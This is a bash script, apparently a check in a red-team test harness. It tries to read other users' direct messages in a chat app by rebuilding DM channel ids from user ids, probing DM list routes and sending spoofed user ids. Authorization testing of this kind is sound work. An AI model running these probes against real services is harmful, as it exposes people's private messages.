#!/usr/bin/env bash
# Attack: find and read other people's direct messages.
#
# A DM is a channel with exactly two members. POST /api/dms {user_id} returns
# the DM between the caller and that user, which is fine, but it also shows how
# DM channel ids are built. If the id is made from the two user ids (for
# example "dm-3-7"), the outsider can write down the id of the DM between any
# two other users and ask for it. The outsider also tries the list routes for
# DMs, and passes a second user id in the body in case the app trusts it.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
t=$(outsider); me=$(my_id "$t")
us=$(user_ids "$t" | head -30)
cands=$(for u in $us; do
  [ "$u" = "$me" ] && continue
  d=$(api "$t" POST /api/dms "{\"user_id\":$(jid "$u")}" | python3 -c 'import sys,json
try: print(json.load(sys.stdin).get("channel_id") or "")
except Exception: print("")')
  [ -z "$d" ] && continue
  # rebuild the id for every other pair by swapping my id for a third user's id
  python3 -c '
import re, sys
d, me, u, others = sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4:]
if re.search(r"(?<![0-9A-Za-z])%s(?![0-9A-Za-z])" % re.escape(me), d):
    for o in others:
        if o in (me, u): continue
        print(re.sub(r"(?<![0-9A-Za-z])%s(?![0-9A-Za-z])" % re.escape(me), o, d))
        a, b = sorted([o, u], key=lambda x: (len(x), x))
        print(re.sub(r"[0-9A-Za-z]+([^0-9A-Za-z]+)[0-9A-Za-z]+$", lambda m: a + m.group(1) + b, d))' "$d" "$me" "$u" $us
done | awk '!s[$0]++' | head -400)
{ api "$t" GET /api/dms; api "$t" GET "/api/dms?all=1"; api "$t" GET /api/conversations
  for u in $us; do
    api "$t" GET "/api/dms/$u"; api "$t" GET "/api/dms?user_id=$u"; api "$t" GET "/api/users/$u/dms"
    for v in $(echo $us | cut -d' ' -f1-8); do
      [ "$u" = "$v" ] && continue
      api "$t" POST /api/dms "{\"user_id\":$(jid "$u"),\"other_user_id\":$(jid "$v"),\"user_ids\":[$(jid "$u"),$(jid "$v")]}"
    done
  done | tee "$RT_TMP/rt_dmresp" 
  for c in $cands $(harvest channel < "$RT_TMP/rt_dmresp"); do read_channel "$t" "$c"; done
} | flags
